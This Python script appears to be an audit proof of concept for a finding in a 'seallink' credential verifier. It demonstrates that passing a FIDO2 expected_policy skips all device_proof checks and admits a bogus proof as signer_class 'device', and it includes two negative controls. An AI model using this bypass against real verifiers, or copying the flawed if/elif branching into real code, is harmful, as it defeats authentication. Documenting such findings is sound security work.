#!/usr/bin/env python3
"""PoC for F-12 [HIGH, Class I — H1-05 2nd-order]:
verify_statement() Silently Skips ALL device_proof Verification When expected_policy Is FIDO2,
Stamping signer_class="device" Without Checking Manifest, Merkle Proof, Device Seal, Ceiling, or is_foreign_service:
  - tools/seallink_verifier.py:16144-16151 allows passing BOTH a FIDO2 expected_policy
    (alg in {"fido2-es256", "fido2-eddsa"}) AND an arbitrary device_proof.
  - Because lines 16202 vs 16317 use `if expected_policy is not None: ... elif device_proof is not None:`,
    the ENTIRE device_proof verification block (is_foreign_service ban, owner_manifest resolution,
    sets.devices Merkle proof, device_seal liveness, scope_ceiling, uv presence) is skipped!
  - Line 16316 then stamps res.details["signer_class"] = "device" and ADMITS — EVEN with
    device_proof={"bogus": True}, owner_manifest=None, AND is_foreign_service=True!

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import base64
import hashlib
import pathlib
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def sign_fido2_es256_statement(
    stmt_p: dict,
    sk_p256: bytes,
    rp_id: str,
    origin: str,
    *,
    flags: int = 0x01,  # UP only (NO UV = 0x04!)
) -> dict:
    pk33 = sl.p256_compressed_pubkey(sk_p256)
    digest = sl.signing_digest(stmt_p)
    sig_entry = sl.fido2_sign_entry("fido2-es256", digest, sk_p256, rp_id, origin=origin, flags=flags)
    return {
        "payload": stmt_p,
        "signatures": {
            "policy": {"m": 1, "alg": "fido2-es256", "rp_id": rp_id, "pks": [pk33]},
            "sigs": [sig_entry],
        },
    }


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True

    sk_own = sl.deterministic_privkey("f12-own")
    pk_own33 = sl.compressed_pubkey(sk_own)
    own_pol = {"kind": "key", "pk": pk_own33}
    own_spk = sl.compile_script_policy(own_pol)[0].hex()
    sk_p256 = sl.deterministic_privkey("f12-fido2-p256")
    pk_p256 = sl.p256_compressed_pubkey(sk_p256)

    now = int(time.time())
    tip_h = 150
    bhashes = {h: h32(f"f12-b-{h}") for h in range(95, tip_h + 1)}
    blocks = {bh: h for h, bh in bhashes.items()}
    btimes = {bh: now - (tip_h - h) * 600 - 60 for h, bh in bhashes.items()}

    reg_txid = h32("f12-reg")
    out_fu = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(own_spk),
        name=b"id/f12-alice",
        rand=b"\x12" * 20,
        value=b"{}",
    ).hex()

    cv_raw = {
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "tip_height": tip_h,
        "tip_hash": bhashes[tip_h],
        "tip_header_time": now - 60,
        "now": now,
        "clock_watermark": now - 10,
        "tip_first_sight": now - 30,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": tip_h,
        "comparison_peers": [{"healthy": True, "height": tip_h, "hash_at_tip": bhashes[tip_h]}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bhashes[tip_h]},
            "end": {"height": tip_h, "hash": bhashes[tip_h]},
        },
        "blocks": blocks,
        "block_times": btimes,
        "txs": {},
        "utxos": {},
        "spent_by": {},
        "names": {
            "id/f12-alice": {
                "registration": {"txid": reg_txid, "vout": 0},
                "updates": [
                    {
                        "op": "NAME_FIRSTUPDATE",
                        "txid": reg_txid,
                        "vout": 0,
                        "confirmed_height": 100,
                        "block_hash": bhashes[100],
                        "version": 0x7100,
                        "owner_policy": own_pol,
                        "output_script_hex": out_fu,
                        "value_raw": "{}",
                        "witness_w": True,
                        "firstupdate_self_funded": True,
                    }
                ],
            }
        },
    }
    ch = sv.ChainView(cv_raw)
    iss_pin = {"name": "id/f12-alice", "registration": {"txid": reg_txid, "vout": 0}, "owner_policy": own_pol}

    stmt_p = {
        "type": "seallink-statement/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "issuer": iss_pin,
        "statement_kind": "transport-binding",
        "subject": {
            "transport": "https-tls-spki",
            "endpoint": "https://example.org/sl",
            "key_alg": "sha256-spki",
            "key_hex": h32("f12-spki"),
        },
        "seq": 1,
        "not_before": now - 60,
        "not_after": now + 3600,
    }
    rp_id = "example.org"
    origin = "https://example.org"
    fido2_env = sign_fido2_es256_statement(stmt_p, sk_p256, rp_id, origin, flags=0x01)
    fido2_pol = {"m": 1, "alg": "fido2-es256", "rp_id": rp_id, "pks": [pk_p256]}

    # --- EXPLOIT: Pass FIDO2 expected_policy + COMPLETELY BOGUS device_proof + owner_manifest=None + is_foreign_service=True! ---
    res_exp = v.verify_statement(
        fido2_env,
        ch,
        expected_policy=fido2_pol,
        trust_root_pin=iss_pin,
        device_proof={"completely": "bogus", "not_even_a_proof": True},
        owner_manifest=None,
        is_foreign_service=True,
        expected_rp_id=rp_id,
        expected_hosts={rp_id},
    )
    assert res_exp.verdict == "ADMIT", f"Expected F-12 exploit ADMIT, got {res_exp}"
    assert res_exp.details.get("signer_class") == "device", res_exp.details

    # --- NEGATIVE CONTROL (1): Same call with expected_policy=None enters elif device_proof -> refuses DEVICE_UNAUTHORIZED (foreign) ---
    res_neg1 = v.verify_statement(
        fido2_env,
        ch,
        expected_policy=None,
        trust_root_pin=iss_pin,
        device_proof={"completely": "bogus"},
        owner_manifest=None,
        is_foreign_service=True,
        expected_rp_id=rp_id,
        expected_hosts={rp_id},
    )
    assert res_neg1.verdict == "REFUSE" and res_neg1.refusal_code == "DEVICE_UNAUTHORIZED", res_neg1

    # --- NEGATIVE CONTROL (2): Same call with non-FIDO2 BIP-340 expected_policy + device_proof refuses DEVICE_UNAUTHORIZED ---
    sk_bip = sl.deterministic_privkey("f12-bip")
    bip_pol = {"m": 1, "pks": [sl.xonly_pubkey(sk_bip)]}
    bip_env = sl.sign_envelope(stmt_p, [sk_bip])
    res_neg2 = v.verify_statement(
        bip_env,
        ch,
        expected_policy=bip_pol,
        trust_root_pin=iss_pin,
        device_proof={"completely": "bogus"},
        owner_manifest=None,
        is_foreign_service=True,
    )
    assert res_neg2.verdict == "REFUSE" and res_neg2.refusal_code == "DEVICE_UNAUTHORIZED", res_neg2

    print(
        "PASS F-12: Confirmed verify_statement() skips ALL device_proof/manifest/seal/ceiling/is_foreign_service "
        "checks when expected_policy is FIDO2 while stamping signer_class='device' + 2 negative controls."
    )


if __name__ == "__main__":
    main()
